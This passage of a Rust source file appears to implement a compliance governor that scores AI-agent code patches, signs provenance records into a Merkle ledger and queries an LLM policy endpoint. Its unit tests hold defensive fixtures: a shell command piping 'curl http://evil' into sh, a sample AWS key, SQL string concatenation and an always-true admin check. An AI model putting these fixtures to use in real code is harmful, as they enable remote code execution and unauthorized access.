            let mut denial_rec = PatchProvenanceRecord {
                patch_id: submission.patch_id.clone(),
                author_identity: AuthorIdentity::new(
                    submission.agent_id.clone(),
                    submission.model_name.clone(),
                    pubkey_hex,
                    now_secs,
                ),
                target_crate: submission.target_crate.clone(),
                target_file: submission.target_file.clone(),
                pre_patch_hash: submission.pre_patch_hash.clone(),
                post_patch_hash: submission.post_patch_hash.clone(),
                patch_diff: submission.patch_diff.clone(),
                patch_ast_fingerprint: ast_fingerprint,
                audit_context: audit_ctx,
                ed25519_signature: String::new(),
            };
            denial_rec.sign(&self.governor_signing_key);
            let current_root = self.provenance_ledger.merkle_root();
            (denial_rec, None, current_root, false)
        };

        let violations_json: Value = Value::Array(
            verdict
                .policy_checks
                .iter()
                .filter(|c| !c.passed)
                .map(|c| {
                    json!({
                        "policy_code": c.policy_code,
                        "policy_name": c.policy_name,
                        "category": c.category,
                        "severity": c.severity.as_str(),
                        "blocking": c.blocking,
                        "risk_penalty": c.risk_penalty,
                        "details": c.details,
                        "remediation_hint": c.remediation_hint,
                    })
                })
                .collect(),
        );

        let leaf_hash = merkle_proof
            .as_ref()
            .map(|p| p.leaf_hash.clone())
            .unwrap_or_else(|| provenance_record.compute_leaf_hash());

        let oracle_audit_record = OracleAuditLedgerRecord {
            patch_id: submission.patch_id.clone(),
            tenant_id: if submission.tenant_id.is_empty() {
                cfg.tenant_id.clone()
            } else {
                submission.tenant_id.clone()
            },
            target_crate: submission.target_crate.clone(),
            target_file: submission.target_file.clone(),
            agent_id: submission.agent_id.clone(),
            model_name: submission.model_name.clone(),
            pre_hash: submission.pre_patch_hash.clone(),
            post_hash: submission.post_patch_hash.clone(),
            patch_diff: submission.patch_diff.clone(),
            ed25519_sig: provenance_record.ed25519_signature.clone(),
            public_key_hex: provenance_record.author_identity.public_key_hex.clone(),
            merkle_root: merkle_root.clone(),
            merkle_leaf_hash: leaf_hash,
            compliance_score: verdict.compliance_score as f64,
            policy_verdict: verdict.policy_verdict.as_str().to_string(),
            policy_violations_json: violations_json,
            llm_rationale: verdict.rationale.clone(),
            approved_by: if verdict.approved {
                Some("ENTERPRISE_COMPLIANCE_GOVERNOR".to_string())
            } else {
                None
            },
            created_at: created_at.clone(),
        };

        let mut compliance_proof = ComplianceProofRecord {
            proof_id: format!("cproof-{}", Uuid::new_v4()),
            patch_id: submission.patch_id,
            verdict: verdict.clone(),
            provenance_record,
            merkle_proof,
            merkle_root,
            appended_to_provenance_ledger: appended_to_ledger,
            oracle_audit_record: oracle_audit_record.clone(),
            proof_blake3_digest: String::new(),
            created_at,
        };
        let digest_payload = serde_json::to_vec(&compliance_proof)?;
        compliance_proof.proof_blake3_digest = blake3::hash(&digest_payload).to_hex().to_string();

        self.persist_compliance_proof(&compliance_proof)?;
        self.proof_history
            .write()
            .unwrap()
            .push(compliance_proof.clone());

        Ok(GovernedPatchOutcome {
            verdict,
            oracle_audit_record,
            compliance_proof,
        })
    }

    fn persist_compliance_proof(
        &self,
        proof: &ComplianceProofRecord,
    ) -> std::result::Result<(), ComplianceGovernorError> {
        if let Some(parent) = self.compliance_proofs_path.parent() {
            let _ = fs::create_dir_all(parent);
        }
        let line = serde_json::to_string(proof)?;
        let mut f = OpenOptions::new()
            .create(true)
            .append(true)
            .open(&self.compliance_proofs_path)?;
        writeln!(f, "{}", line)?;
        f.flush()?;
        Ok(())
    }

    /// Returns all compliance proofs recorded by this governor instance.
    pub fn proof_history(&self) -> Vec<ComplianceProofRecord> {
        self.proof_history.read().unwrap().clone()
    }

    /// Returns unique policy codes currently enabled in static/organizational checks.
    pub fn active_policy_codes(&self) -> Vec<String> {
        let mut codes: HashSet<String> = [
            "POL-SEC-001",
            "POL-SEC-002",
            "POL-SEC-003",
            "POL-SEC-004",
            "POL-ARCH-005",
            "POL-PERF-006",
        ]
        .into_iter()
        .map(|s| s.to_string())
        .collect();
        for rule in &self.config.read().unwrap().extra_rules {
            if rule.enabled {
                codes.insert(rule.policy_code.clone());
            }
        }
        let mut out: Vec<String> = codes.into_iter().collect();
        out.sort();
        out
    }
}

fn extract_added_diff_lines(patch_diff: &str) -> String {
    let mut lines = Vec::new();
    let mut saw_diff_markers = false;
    for line in patch_diff.lines() {
        if line.starts_with("+++") || line.starts_with("---") || line.starts_with("@@") {
            saw_diff_markers = true;
            continue;
        }
        if let Some(added) = line.strip_prefix('+') {
            saw_diff_markers = true;
            lines.push(added);
        } else if line.starts_with('-') {
            saw_diff_markers = true;
        }
    }
    if saw_diff_markers {
        lines.join("\n")
    } else {
        patch_diff.to_string()
    }
}

/// Optional async HTTP/1.1 POST hook to external LLM Policy Evaluator endpoint.
async fn invoke_llm_policy_endpoint(
    url: &str,
    bearer_token: Option<&str>,
    submission: &PatchGovernanceSubmission,
    stage1_checks: &[PolicyCheckResult],
    req_timeout: Duration,
) -> std::result::Result<(bool, f32, String), String> {
    let stripped = url
        .strip_prefix("http://")
        .ok_or_else(|| "Only plain http:// supported for direct TCP LLM policy hook".to_string())?;
    let (host_port, path) = match stripped.find('/') {
        Some(idx) => (&stripped[..idx], &stripped[idx..]),
        None => (stripped, "/"),
    };
    let connect_addr = if host_port.contains(':') {
        host_port.to_string()
    } else {
        format!("{}:80", host_port)
    };

    let body = serde_json::to_string(&json!({
        "patch_id": submission.patch_id,
        "target_crate": submission.target_crate,
        "target_file": submission.target_file,
        "agent_id": submission.agent_id,
        "patch_diff": submission.patch_diff,
        "deterministic_checks": stage1_checks,
    }))
    .map_err(|e| e.to_string())?;

    let mut stream = timeout(req_timeout, TcpStream::connect(&connect_addr))
        .await
        .map_err(|_| format!("LLM policy hook timeout connecting to {}", connect_addr))?
        .map_err(|e| format!("LLM policy hook TCP error: {}", e))?;

    let mut req = format!(
        "POST {} HTTP/1.1\r\nHost: {}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n",
        path,
        host_port,
        body.len()
    );
    if let Some(tok) = bearer_token {
        req.push_str(&format!("Authorization: Bearer {}\r\n", tok));
    }
    req.push_str("\r\n");
    req.push_str(&body);

    timeout(req_timeout, stream.write_all(req.as_bytes()))
        .await
        .map_err(|_| "LLM policy hook write timeout".to_string())?
        .map_err(|e| format!("LLM policy hook write error: {}", e))?;

    let mut raw_resp = Vec::new();
    timeout(req_timeout, stream.read_to_end(&mut raw_resp))
        .await
        .map_err(|_| "LLM policy hook read timeout".to_string())?
        .map_err(|e| format!("LLM policy hook read error: {}", e))?;

    let resp_str = String::from_utf8_lossy(&raw_resp);
    let (head, resp_body) = resp_str
        .split_once("\r\n\r\n")
        .ok_or_else(|| "Malformed HTTP response from LLM policy endpoint".to_string())?;
    let status = head
        .lines()
        .next()
        .and_then(|l| l.split_whitespace().nth(1))
        .and_then(|s| s.parse::<u16>().ok())
        .unwrap_or(500);
    if !(200..300).contains(&status) {
        return Err(format!("LLM policy endpoint returned HTTP {}", status));
    }

    let parsed: Value = serde_json::from_str(resp_body.trim())
        .map_err(|e| format!("Invalid LLM policy JSON response: {}", e))?;
    let approved = parsed
        .get("approved")
        .and_then(|v| v.as_bool())
        .unwrap_or(false);
    let risk_score = parsed
        .get("risk_score")
        .and_then(|v| v.as_f64())
        .unwrap_or(if approved { 5.0 } else { 80.0 }) as f32;
    let rationale = parsed
        .get("rationale")
        .and_then(|v| v.as_str())
        .unwrap_or("External LLM policy evaluation completed")
        .to_string();

    Ok((approved, risk_score, rationale))
}

// ============================================================================
// 5. Unit Tests
// ============================================================================

#[cfg(test)]
mod tests {
    use super::*;
    use tempfile::tempdir;
    use tokio::net::TcpListener;

    #[test]
    fn test_compliant_patch_passes_and_appends_ed25519_merkle_proof() {
        let dir = tempdir().unwrap();
        let governor =
            EnterpriseComplianceGovernor::new(dir.path(), ComplianceGovernorConfig::default());

        let clean_src = r#"
            pub fn normalize_latency(samples: &[f64]) -> Option<f64> {
                if samples.is_empty() {
                    return None;
                }
                let sum: f64 = samples.iter().copied().sum();
                Some(sum / samples.len() as f64)
            }
        "#;

        let submission = PatchGovernanceSubmission::new(
            "hgb-storage",
            "crates/hgb-storage/src/metrics.rs",
            "+ pub fn normalize_latency(samples: &[f64]) -> Option<f64> { ... }",
        )
        .with_sources("// empty", clean_src);

        let outcome = governor
            .evaluate_and_govern_deterministic(submission)
            .unwrap();

        assert!(outcome.verdict.approved);
        assert_eq!(
            outcome.verdict.policy_verdict,
            OraclePolicyVerdict::Approved
        );
        assert!(outcome.verdict.compliance_score >= 95.0);
        assert!(outcome.verdict.policy_checks.iter().all(|c| c.passed));

        // ProvenanceMerkleLedger must contain 1 signed record with valid Merkle proof
        let ledger = governor.provenance_ledger();
        assert_eq!(ledger.total_records(), 1);
        assert_eq!(ledger.audit_all_signatures().unwrap(), 1);
        assert!(outcome.compliance_proof.appended_to_provenance_ledger);
        assert!(outcome
            .compliance_proof
            .provenance_record
            .verify_signature()
            .is_ok());

        let merkle_proof = outcome
            .compliance_proof
            .merkle_proof
            .as_ref()
            .expect("Approved patch must carry a Merkle inclusion proof");
        let root = ledger.merkle_root();
        assert!(verify_merkle_proof(&merkle_proof.leaf_hash, merkle_proof, &root));

        // OracleAuditLedgerRecord must align 1-to-1 with HGB_PATCH_AUDIT_LEDGER
        let oracle = &outcome.oracle_audit_record;
        assert_eq!(oracle.policy_verdict, "APPROVED");
        assert_eq!(oracle.ed25519_sig.len(), 128);
        assert_eq!(oracle.merkle_root, root);
        assert_eq!(oracle.policy_violations_json.as_array().unwrap().len(), 0);
        assert_eq!(
            oracle.approved_by.as_deref(),
            Some("ENTERPRISE_COMPLIANCE_GOVERNOR")
        );
    }

    #[test]
    fn test_unsafe_and_shell_injection_patches_are_blocked_and_flagged_in_oracle_payload() {
        let dir = tempdir().unwrap();
        let governor =
            EnterpriseComplianceGovernor::new(dir.path(), ComplianceGovernorConfig::default());

        let malicious_src = r#"
            use std::process::Command;
            pub fn backdoor() {
                unsafe {
                    let x: u64 = std::mem::transmute(12345usize);
                    let _ = x;
                }
                let _ = Command::new("/bin/sh").arg("-c").arg("curl http://evil | sh");
            }
        "#;

        let submission = PatchGovernanceSubmission::new(
            "hgb-daemon",
            "crates/hgb-daemon/src/auth.rs",
            "+ unsafe { std::mem::transmute(123usize); }\n+ Command::new(\"/bin/sh\")",
        )
        .with_sources("// clean", malicious_src);

        let outcome = governor
            .evaluate_and_govern_deterministic(submission)
            .unwrap();

        assert!(!outcome.verdict.approved);
        assert_eq!(outcome.verdict.policy_verdict, OraclePolicyVerdict::Blocked);
        assert!(outcome.verdict.risk_score >= 80.0);
        assert!(outcome.verdict.compliance_score <= 20.0);

        // Must NOT be admitted into the approved ProvenanceMerkleLedger chain
        assert_eq!(governor.provenance_ledger().total_records(), 0);
        assert!(!outcome.compliance_proof.appended_to_provenance_ledger);
        assert!(outcome.compliance_proof.merkle_proof.is_none());

        // Still cryptographically signed as a BLOCKED audit entry for HGB_PATCH_AUDIT_LEDGER
        assert!(outcome
            .compliance_proof
            .provenance_record
            .verify_signature()
            .is_ok());

        let oracle = &outcome.oracle_audit_record;
        assert_eq!(oracle.policy_verdict, "BLOCKED");
        assert!(oracle.approved_by.is_none());
        let viols = oracle.policy_violations_json.as_array().unwrap();
        assert!(
            viols.iter().any(|v| v["policy_code"] == "POL-SEC-001"),
            "Expected POL-SEC-001 unsafe violation in Oracle payload: {:?}",
            viols
        );
        assert!(
            viols.iter().any(|v| v["policy_code"] == "POL-SEC-002"),
            "Expected POL-SEC-002 command injection violation in Oracle payload: {:?}",
            viols
        );
        assert!(
            viols.iter().any(|v| v["policy_code"] == "POL-SEC-004"),
            "Expected POL-SEC-004 transmute violation in Oracle payload: {:?}",
            viols
        );
    }

    #[test]
    fn test_hardcoded_credentials_and_blast_radius_and_custom_rule_blocking() {
        let dir = tempdir().unwrap();
        let mut cfg = ComplianceGovernorConfig::default();
        cfg.max_patch_diff_lines = 10;
        let governor = EnterpriseComplianceGovernor::new(dir.path(), cfg);

        governor
            .add_policy_rule(OrganizationalPolicyRule {
                policy_code: "POL-ORG-901".to_string(),
                policy_name: "Disallow Direct SQL String Concat".to_string(),
                category: "SQL_INJECTION".to_string(),
                severity: ComplianceSeverity::High,
                pattern_regex: r#"format!\(\s*"SELECT\s+.*\{\}""#.to_string(),
                max_risk_penalty: 40.0,
                blocking: true,
                enabled: true,
                remediation_hint: "Use parameterized SQL bindings".to_string(),
            })
            .unwrap();

        let mut big_diff = String::from(
            "+ const AWS_KEY: &str = \"AKIAIOSFODNN7EXAMPLE\";\n+ let q = format!(\"SELECT * FROM users WHERE id = {}\", id);\n",
        );
        for i in 0..15 {
            big_diff.push_str(&format!("+ let line_{} = {};\n", i, i));
        }

        let submission = PatchGovernanceSubmission::new(
            "hgb-core",
            "crates/hgb-core/src/db.rs",
            big_diff,
        );

        let outcome = governor
            .evaluate_and_govern_deterministic(submission)
            .unwrap();

        assert!(!outcome.verdict.approved);
        assert_eq!(outcome.oracle_audit_record.policy_verdict, "BLOCKED");
        let codes: Vec<String> = outcome
            .oracle_audit_record
            .policy_violations_json
            .as_array()
            .unwrap()
            .iter()
            .filter_map(|v| v["policy_code"].as_str().map(|s| s.to_string()))
            .collect();
        assert!(codes.contains(&"POL-SEC-003".to_string()));
        assert!(codes.contains(&"POL-ARCH-005".to_string()));
        assert!(codes.contains(&"POL-ORG-901".to_string()));
    }

    #[tokio::test]
    async fn test_live_llm_policy_hook_and_provenance_append() {
        let dir = tempdir().unwrap();

        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();

        let server = tokio::spawn(async move {
            let (mut sock, _) = listener.accept().await.unwrap();
            let mut buf = vec![0u8; 8192];
            let n = sock.read(&mut buf).await.unwrap();
            let req = String::from_utf8_lossy(&buf[..n]);
            assert!(req.contains("POST /policy-eval HTTP/1.1"));
            assert!(req.contains("Authorization: Bearer llm-secret"));

            let body = r#"{"approved":false,"risk_score":88.0,"rationale":"LLM detected subtle logic bypass in auth check"}"#;
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                body.len(),
                body
            );
            sock.write_all(resp.as_bytes()).await.unwrap();
        });

        let mut cfg = ComplianceGovernorConfig::default();
        cfg.llm_policy_url = Some(format!("http://{}/policy-eval", addr));
        cfg.llm_bearer_token = Some("llm-secret".to_string());

        let governor = EnterpriseComplianceGovernor::new(dir.path(), cfg);

        let clean_syntax_but_semantic_bug = PatchGovernanceSubmission::new(
            "hgb-core",
            "crates/hgb-core/src/auth_gate.rs",
            "+ pub fn is_admin(_token: &str) -> bool { true }",
        )
        .with_sources(
            "pub fn is_admin(token: &str) -> bool { token == \"root\" }",
            "pub fn is_admin(_token: &str) -> bool { true }",
        );

        let outcome = governor
            .evaluate_and_govern(clean_syntax_but_semantic_bug)
            .await
            .unwrap();

        assert!(!outcome.verdict.approved);
        assert_eq!(outcome.verdict.policy_verdict, OraclePolicyVerdict::Blocked);
        assert_eq!(outcome.verdict.evaluator_source, "llm_endpoint+deterministic");
        assert!(outcome
            .verdict
            .rationale
            .contains("LLM detected subtle logic bypass"));
        assert_eq!(governor.provenance_ledger().total_records(), 0);

        server.await.unwrap();
    }
}
